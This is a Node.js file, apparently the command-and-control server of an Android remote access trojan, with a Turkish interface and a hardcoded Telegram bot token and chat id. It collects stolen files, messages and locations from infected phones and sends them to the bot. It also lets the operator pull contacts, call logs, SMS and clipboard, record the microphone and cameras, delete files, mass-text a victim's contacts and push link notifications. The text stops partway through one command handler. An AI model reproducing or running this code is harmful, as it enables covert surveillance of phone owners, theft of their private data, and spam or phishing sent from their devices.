const express = require('express');
const webSocket = require('ws');
const http = require('http')
const telegramBot = require('node-telegram-bot-api')
const uuid4 = require('uuid')
const multer = require('multer');
const bodyParser = require('body-parser')
const axios = require("axios");

const token = '9016794739:AAF2obNhrTnIQKsQS0oziM5Q3NAKYYsFi-I'
const id = '8873203417'
const address = 'https://www.google.com'

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({server: appServer});
const appBot = new telegramBot(token, {polling: true});
const appClients = new Map()

const upload = multer();
app.use(bodyParser.json());

let currentUuid = ''
let currentNumber = ''
let currentTitle = ''

app.get('/', function (req, res) {
    res.send('<h1 align="center">𝙎𝙪𝙣𝙪𝙘𝙪 𝙗𝙖ş𝙖𝙧ı𝙮𝙡𝙖 𝙮ü𝙠𝙡𝙚𝙣𝙙𝙞</h1>')
})

app.post("/uploadFile", upload.single('file'), (req, res) => {
    const name = req.file.originalname
    appBot.sendDocument(id, req.file.buffer, {
            caption: `°• <b>${req.headers.model}</b> 𝙘𝙞𝙝𝙖𝙯ı𝙣𝙙𝙖𝙣 𝙜𝙚𝙡𝙚𝙣 𝙙𝙤𝙨𝙮𝙖`,
            parse_mode: "HTML"
        },
        {
            filename: name,
            contentType: 'application/txt',
        })
    res.send('')
})
app.post("/uploadText", (req, res) => {
    appBot.sendMessage(id, `°• <b>${req.headers.model}</b> 𝙘𝙞𝙝𝙖𝙯ı𝙣𝙙𝙖𝙣 𝙜𝙚𝙡𝙚𝙣 𝙢𝙚𝙨𝙖𝙟\n\n` + req.body['text'], {parse_mode: "HTML"})
    res.send('')
})
app.post("/uploadLocation", (req, res) => {
    appBot.sendLocation(id, req.body['lat'], req.body['lon'])
    appBot.sendMessage(id, `°• <b>${req.headers.model}</b> 𝙘𝙞𝙝𝙖𝙯ı𝙣𝙙𝙖𝙣 𝙜𝙚𝙡𝙚𝙣 𝙠𝙤𝙣𝙪𝙢`, {parse_mode: "HTML"})
    res.send('')
})
appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4()
    const model = req.headers.model
    const battery = req.headers.battery
    const version = req.headers.version
    const brightness = req.headers.brightness
    const provider = req.headers.provider

    ws.uuid = uuid
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider
    })
    appBot.sendMessage(id,
        `°• 𝙔𝙚𝙣𝙞 𝙘𝙞𝙝𝙖𝙯 𝙗𝙖ğ𝙡𝙖𝙣𝙙ı\n\n` +
        `• ᴄİʜᴀᴢ ᴍᴏᴅᴇʟİ : <b>${model}</b>\n` +
        `• Şᴀʀᴊ : <b>${battery}</b>\n` +
        `• ᴀɴᴅʀᴏİᴅ ꜱüʀüᴍü : <b>${version}</b>\n` +
        `• ᴇᴋʀᴀɴ ᴘᴀʀʟᴀᴋʟıĞı : <b>${brightness}</b>\n` +
        `• ᴏᴘᴇʀᴀᴛöʀ : <b>${provider}</b>`,
        {parse_mode: "HTML"}
    )
    ws.on('close', function () {
        appBot.sendMessage(id,
            `°• 𝘾𝙞𝙝𝙖𝙯 𝙗𝙖ğ𝙡𝙖𝙣𝙩ı𝙨ı 𝙠𝙚𝙨𝙞𝙡𝙙𝙞\n\n` +
            `• ᴄİʜᴀᴢ ᴍᴏᴅᴇʟİ : <b>${model}</b>\n` +
            `• Şᴀʀᴊ : <b>${battery}</b>\n` +
            `• ᴀɴᴅʀᴏİᴅ ꜱüʀüᴍü : <b>${version}</b>\n` +
            `• ᴇᴋʀᴀɴ ᴘᴀʀʟᴀᴋʟıĞı : <b>${brightness}</b>\n` +
            `• ᴏᴘᴇʀᴀᴛöʀ : <b>${provider}</b>`,
            {parse_mode: "HTML"}
        )
        appClients.delete(ws.uuid)
    })
})
appBot.on('message', (message) => {
    const chatId = message.chat.id;
    if (message.reply_to_message) {
        if (message.reply_to_message.text.includes('°• 𝙇ü𝙩𝙛𝙚𝙣 𝙎𝙈𝙎 𝙜ö𝙣𝙙𝙚𝙧𝙢𝙚𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙣𝙪𝙢𝙖𝙧𝙖𝙮ı 𝙮𝙖𝙣ı𝙩𝙡𝙖𝙮ı𝙣')) {
            currentNumber = message.text
            appBot.sendMessage(id,
                '°• 𝙃𝙖𝙧𝙞𝙠𝙖, ş𝙞𝙢𝙙𝙞 𝙗𝙪 𝙣𝙪𝙢𝙖𝙧𝙖𝙮𝙖 𝙜ö𝙣𝙙𝙚𝙧𝙢𝙚𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙢𝙚𝙨𝙖𝙟ı 𝙜𝙞𝙧𝙞𝙣\n\n' +
                '• ᴍᴇꜱᴀᴊᴅᴀᴋİ ᴋᴀʀᴀᴋᴛᴇʀ ꜱᴀʏıꜱı İᴢİɴ ᴠᴇʀİʟᴇɴ ꜱıɴıʀı ᴀşᴀʀꜱᴀ ᴍᴇꜱᴀᴊıɴ ɢöɴᴅᴇʀİʟᴍᴇʏᴇᴄᴇğİɴᴇ ᴅİᴋᴋᴀᴛ ᴇᴅİɴ',
                {reply_markup: {force_reply: true}}
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃𝙖𝙧𝙞𝙠𝙖, ş𝙞𝙢𝙙𝙞 𝙗𝙪 𝙣𝙪𝙢𝙖𝙧𝙖𝙮𝙖 𝙜ö𝙣𝙙𝙚𝙧𝙢𝙚𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙢𝙚𝙨𝙖𝙟ı 𝙜𝙞𝙧𝙞𝙣')) {
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message:${currentNumber}/${message.text}`)
                }
            });
            currentNumber = ''
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙏ü𝙢 𝙠𝙞ş𝙞𝙡𝙚𝙧𝙚 𝙜ö𝙣𝙙𝙚𝙧𝙢𝙚𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙢𝙚𝙨𝙖𝙟ı 𝙜𝙞𝙧𝙞𝙣')) {
            const message_to_all = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message_to_all:${message_to_all}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• İ𝙣𝙙𝙞𝙧𝙢𝙚𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙙𝙤𝙨𝙮𝙖𝙣ı𝙣 𝙮𝙤𝙡𝙪𝙣𝙪 𝙜𝙞𝙧𝙞𝙣')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙎𝙞𝙡𝙢𝙚𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙙𝙤𝙨𝙮𝙖𝙣ı𝙣 𝙮𝙤𝙡𝙪𝙣𝙪 𝙜𝙞𝙧𝙞𝙣')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`delete_file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙈𝙞𝙠𝙧𝙤𝙛𝙤𝙣𝙪𝙣 𝙣𝙚 𝙠𝙖𝙙𝙖𝙧 𝙨ü𝙧𝙚 𝙠𝙖𝙮ı𝙩 𝙖𝙡𝙢𝙖𝙨ı𝙣ı 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯𝙞 𝙜𝙞𝙧𝙞𝙣')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`microphone:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝘼𝙣𝙖 𝙠𝙖𝙢𝙚𝙧𝙖𝙣ı𝙣 𝙣𝙚 𝙠𝙖𝙙𝙖𝙧 𝙨ü𝙧𝙚 𝙠𝙖𝙮ı𝙩 𝙖𝙡𝙢𝙖𝙨ı𝙣ı 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯𝙞 𝙜𝙞𝙧𝙞𝙣')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_main:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• Ö𝙣 𝙠𝙖𝙢𝙚𝙧𝙖𝙣ı𝙣 𝙣𝙚 𝙠𝙖𝙙𝙖𝙧 𝙨ü𝙧𝙚 𝙠𝙖𝙮ı𝙩 𝙖𝙡𝙢𝙖𝙨ı𝙣ı 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯𝙞 𝙜𝙞𝙧𝙞𝙣')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_selfie:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃𝙚𝙙𝙚𝙛 𝙘𝙞𝙝𝙖𝙯𝙙𝙖 𝙜ö𝙧ü𝙣𝙢𝙚𝙨𝙞𝙣𝙞 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙢𝙚𝙨𝙖𝙟ı 𝙜𝙞𝙧𝙞𝙣')) {
            const toastMessage = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`toast:${toastMessage}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝘽𝙞𝙡𝙙𝙞𝙧𝙞𝙢 𝙤𝙡𝙖𝙧𝙖𝙠 𝙜ö𝙧ü𝙣𝙢𝙚𝙨𝙞𝙣𝙞 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙢𝙚𝙨𝙖𝙟ı 𝙜𝙞𝙧𝙞𝙣')) {
            const notificationMessage = message.text
            currentTitle = notificationMessage
            appBot.sendMessage(id,
                '°• 𝙃𝙖𝙧𝙞𝙠𝙖, ş𝙞𝙢𝙙𝙞 𝙗𝙞𝙡𝙙𝙞𝙧𝙞𝙢𝙞𝙣 𝙖ç𝙖𝙘𝙖ğı 𝙗𝙖ğ𝙡𝙖𝙣𝙩ı𝙮ı 𝙜𝙞𝙧𝙞𝙣\n\n' +
                '• ʜᴇᴅᴇꜰ ʙİʟᴅİʀİᴍᴇ ᴛıᴋʟᴀᴅıĞıɴᴅᴀ ɢİʀᴅİğİɴİᴢ ʙᴀğʟᴀɴᴛı ᴀçıʟᴀᴄᴀᴋᴛıʀ',
                {reply_markup: {force_reply: true}}
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃𝙖𝙧𝙞𝙠𝙖, ş𝙞𝙢𝙙𝙞 𝙗𝙞𝙡𝙙𝙞𝙧𝙞𝙢𝙞𝙣 𝙖ç𝙖𝙘𝙖ğı 𝙗𝙖ğ𝙡𝙖𝙣𝙩ı𝙮ı 𝙜𝙞𝙧𝙞𝙣')) {
            const link = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`show_notification:${currentTitle}/${link}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• Ç𝙖𝙡𝙢𝙖𝙠 𝙞𝙨𝙩𝙚𝙙𝙞ğ𝙞𝙣𝙞𝙯 𝙨𝙚𝙨 𝙗𝙖ğ𝙡𝙖𝙣𝙩ı𝙨ı𝙣ı 𝙜𝙞𝙧𝙞𝙣')) {
            const audioLink = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`play_audio:${audioLink}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
                '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
    }
    if (id == chatId) {
        if (message.text == '/start') {
            appBot.sendMessage(id,
                '°• 𝙁𝙞𝙭𝙤 𝙙𝙚𝙫 𝙥𝙖𝙣𝙚𝙡𝙚 𝙝𝙤ş 𝙜𝙚𝙡𝙙𝙞𝙣𝙞𝙯\n\n' +
                '• ᴜʏɢᴜʟᴀᴍᴀ ʜᴇᴅᴇꜰ ᴄİʜᴀᴢᴅᴀ ʏüᴋʟüʏꜱᴇ ʙᴀğʟᴀɴᴛıʏı ʙᴇᴋʟᴇʏİɴ\n\n' +
                '• ʙᴀğʟᴀɴᴛı ᴍᴇꜱᴀᴊı ᴀʟᴅıĞıɴıᴢᴅᴀ ʜᴇᴅᴇꜰ ᴄİʜᴀᴢ ʙᴀğʟᴀɴᴍış ᴠᴇ ᴋᴏᴍᴜᴛ ᴀʟᴍᴀʏᴀ ʜᴀᴢıʀ ᴅᴇᴍᴇᴋᴛİʀ\n\n' +
                '• ᴋᴏᴍᴜᴛ ʙᴜᴛᴏɴᴜɴᴀ ᴛıᴋʟᴀʏıᴘ İꜱᴛᴇᴅİğİɴİᴢ ᴄİʜᴀᴢı ꜱᴇçİɴ ᴠᴇ ᴋᴏᴍᴜᴛʟᴀʀ ᴀʀᴀꜱıɴᴅᴀɴ İꜱᴛᴇᴅİğİɴİᴢ ᴋᴏᴍᴜᴛᴜ ꜱᴇçİɴ\n\n' +
                '• ʙᴏᴛᴛᴀ ʜᴇʀʜᴀɴɢİ ʙİʀ ʏᴇʀᴅᴇ ᴛᴀᴋıʟıʀꜱᴀɴıᴢ /start ᴋᴏᴍᴜᴛᴜɴᴜ ɢöɴᴅᴇʀİɴ\n\n' +
                'https://t.me/DARK_DEV_OFC',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.text == '𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '°• 𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯 𝙗𝙪𝙡𝙪𝙣𝙢𝙪𝙮𝙤𝙧\n\n' +
                    '• ᴜʏɢᴜʟᴀᴍᴀɴıɴ ʜᴇᴅᴇꜰ ᴄİʜᴀᴢᴅᴀ ʏüᴋʟü ᴏʟᴅᴜğᴜɴᴅᴀɴ ᴇᴍİɴ ᴏʟᴜɴ'
                )
            } else {
                let text = '°• 𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧ı𝙣 𝙡𝙞𝙨𝙩𝙚𝙨𝙞 :\n\n'
                appClients.forEach(function (value, key, map) {
                    text += `• ᴄİʜᴀᴢ ᴍᴏᴅᴇʟİ : <b>${value.model}</b>\n` +
                        `• Şᴀʀᴊ : <b>${value.battery}</b>\n` +
                        `• ᴀɴᴅʀᴏİᴅ ꜱüʀüᴍü : <b>${value.version}</b>\n` +
                        `• ᴇᴋʀᴀɴ ᴘᴀʀʟᴀᴋʟıĞı : <b>${value.brightness}</b>\n` +
                        `• ᴏᴘᴇʀᴀᴛöʀ : <b>${value.provider}</b>\n\n`
                })
                appBot.sendMessage(id, text, {parse_mode: "HTML"})
            }
        }
        if (message.text == '𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '°• 𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯 𝙗𝙪𝙡𝙪𝙣𝙢𝙪𝙮𝙤𝙧\n\n' +
                    '• ᴜʏɢᴜʟᴀᴍᴀɴıɴ ʜᴇᴅᴇꜰ ᴄİʜᴀᴢᴅᴀ ʏüᴋʟü ᴏʟᴅᴜğᴜɴᴅᴀ ᴇᴍİɴ ᴏʟᴜɴ'
                )
            } else {
                const deviceListKeyboard = []
                appClients.forEach(function (value, key, map) {
                    deviceListKeyboard.push([{
                        text: value.model,
                        callback_data: 'device:' + key
                    }])
                })
                appBot.sendMessage(id, '°• 𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧𝙢𝙖𝙠 𝙞ç𝙞𝙣 𝙘𝙞𝙝𝙖𝙯 𝙨𝙚ç𝙞𝙣', {
                    "reply_markup": {
                        "inline_keyboard": deviceListKeyboard,
                    },
                })
            }
        }
    } else {
        appBot.sendMessage(id, '°• 𝙀𝙧𝙞ş𝙞𝙢 𝙧𝙚𝙙𝙙𝙚𝙙𝙞𝙡𝙙𝙞')
    }
})
appBot.on("callback_query", (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data
    const commend = data.split(':')[0]
    const uuid = data.split(':')[1]
    console.log(uuid)
    if (commend == 'device') {
        appBot.editMessageText(`°• <b>${appClients.get(data.split(':')[1]).model}</b> 𝙘𝙞𝙝𝙖𝙯ı 𝙞ç𝙞𝙣 𝙠𝙤𝙢𝙪𝙩 𝙨𝙚ç𝙞𝙣`, {
            width: 10000,
            chat_id: id,
            message_id: msg.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {text: '𝙐𝙮𝙜𝙪𝙡𝙖𝙢𝙖𝙡𝙖𝙧', callback_data: `apps:${uuid}`},
                        {text: '𝘾𝙞𝙝𝙖𝙯 𝙗𝙞𝙡𝙜𝙞𝙨𝙞', callback_data: `device_info:${uuid}`}
                    ],
                    [
                        {text: '𝘿𝙤𝙨𝙮𝙖 𝙖𝙡', callback_data: `file:${uuid}`},
                        {text: '𝘿𝙤𝙨𝙮𝙖 𝙨𝙞𝙡', callback_data: `delete_file:${uuid}`}
                    ],
                    [
                        {text: '𝙋𝙖𝙣𝙤', callback_data: `clipboard:${uuid}`},
                        {text: '𝙈𝙞𝙠𝙧𝙤𝙛𝙤𝙣', callback_data: `microphone:${uuid}`},
                    ],
                    [
                        {text: '𝘼𝙣𝙖 𝙠𝙖𝙢𝙚𝙧𝙖', callback_data: `camera_main:${uuid}`},
                        {text: 'Ö𝙣 𝙠𝙖𝙢𝙚𝙧𝙖', callback_data: `camera_selfie:${uuid}`}
                    ],
                    [
                        {text: '𝙆𝙤𝙣𝙪𝙢', callback_data: `location:${uuid}`},
                        {text: '𝙏𝙤𝙖𝙨𝙩 𝙢𝙚𝙨𝙖𝙟ı', callback_data: `toast:${uuid}`}
                    ],
                    [
                        {text: '𝘼𝙧𝙖𝙢𝙖𝙡𝙖𝙧', callback_data: `calls:${uuid}`},
                        {text: '𝙆𝙞ş𝙞𝙡𝙚𝙧', callback_data: `contacts:${uuid}`}
                    ],
                    [
                        {text: '𝙏𝙞𝙩𝙧𝙚ş𝙞𝙢', callback_data: `vibrate:${uuid}`},
                        {text: '𝘽𝙞𝙡𝙙𝙞𝙧𝙞𝙢 𝙜ö𝙨𝙩𝙚𝙧', callback_data: `show_notification:${uuid}`}
                    ],
                    [
                        {text: '𝙈𝙚𝙨𝙖𝙟𝙡𝙖𝙧', callback_data: `messages:${uuid}`},
                        {text: '𝙈𝙚𝙨𝙖𝙟 𝙜ö𝙣𝙙𝙚𝙧', callback_data: `send_message:${uuid}`}
                    ],
                    [
                        {text: '𝙎𝙚𝙨 ç𝙖𝙡', callback_data: `play_audio:${uuid}`},
                        {text: '𝙎𝙚𝙨𝙞 𝙙𝙪𝙧𝙙𝙪𝙧', callback_data: `stop_audio:${uuid}`},
                    ],
                    [
                        {
                            text: '𝙏ü𝙢 𝙠𝙞ş𝙞𝙡𝙚𝙧𝙚 𝙢𝙚𝙨𝙖𝙟 𝙜ö𝙣𝙙𝙚𝙧',
                            callback_data: `send_message_to_all:${uuid}`
                        }
                    ],
                ]
            },
            parse_mode: "HTML"
        })
    }
    if (commend == 'calls') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('calls');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
            '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'contacts') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('contacts');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
            '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'messages') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('messages');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
            '• ʙİʀᴋᴀç ᴀɴ İçİɴᴅᴇ ʏᴀɴıᴛ ᴀʟᴀᴄᴀᴋꜱıɴıᴢ',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["𝘽𝙖ğ𝙡ı 𝙘𝙞𝙝𝙖𝙯𝙡𝙖𝙧"], ["𝙆𝙤𝙢𝙪𝙩 ç𝙖𝙡ıŞ𝙩ı𝙧"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'apps') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('apps');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '°• İ𝙨𝙩𝙚ğ𝙞𝙣𝙞𝙯 𝙞ş𝙡𝙚𝙣𝙞𝙮𝙤𝙧\n\n' +
